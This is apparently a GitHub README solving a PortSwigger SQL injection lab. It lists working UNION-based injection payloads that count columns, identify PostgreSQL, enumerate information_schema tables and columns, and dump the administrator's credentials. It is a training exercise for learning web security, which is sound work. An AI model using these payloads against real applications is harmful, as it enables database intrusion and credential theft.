# PORTSWIGGER-LABS-1
# Description 
this repository contains the solution of the following portswigger lab.
https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-non-oracle

# Analysis

1. find the number of columns
   
   'order by 2-- gave me ok
   
   'order by 3-- this gave me internal error so the column is two
   
   number of column = 2
   
   
   <img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/5334dfbb-aa4a-47c2-9766-6c6367ea29ea" />

3. find data type of the column
   'union select 'text','text'--
   
   we can easily determine the data type of both columns easily from the pet category it self
   
    
   <img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/2a0c2704-3be1-4304-891c-3e028c3c1829" />

5. find the table name
   to determine the table name i need to determine the version of the database and its name from given hint

   <img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/f2d8d353-c2f2-44b9-9faa-6fa4d906444f" />
   
   'union SELECT @@version,null-- this gives error not the right version
   'union SELECT version(),null-- this is the right version the lab is using which is PostgreSQL
   
   <img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/effaf449-97ba-4bcf-8471-c8251778cfa4" />
   
   'union SELECT table_name,null FROM information_schema.tables-- THIS lists for me available tables from those i have chosen the one starts with users which is users_cbnlgp.

   <img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/70c713ae-4cf8-4ca7-ad92-f140d279cc9d" />

6. find columns that contain username and password
   'union SELECT column_name,null FROM information_schema.columns WHERE table_name ='users_cbnlgp'-- this gave me list of columns of the table from that i have searched for username and password and get
   username_gwfmgn column1
   password_gpppcj column2
   

<img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/bfb16e14-1e69-4995-a298-8df4af746c22" />

5. find administrator username and his password
   'union SELECT username_gwfmgn,password_gpppcj FROM users_cbnlgp--

<img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/f25b1b3a-ab83-4eea-88d7-b3577b25bb27" />

USERNAME: administrator
PASSWORD: 3o4964df60na771vm43m

<img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/78b262c4-14b1-4590-9921-9fe2ad2a5ab0" />

THEN SUCCESSFULLY SOLVED THE LAB!

   
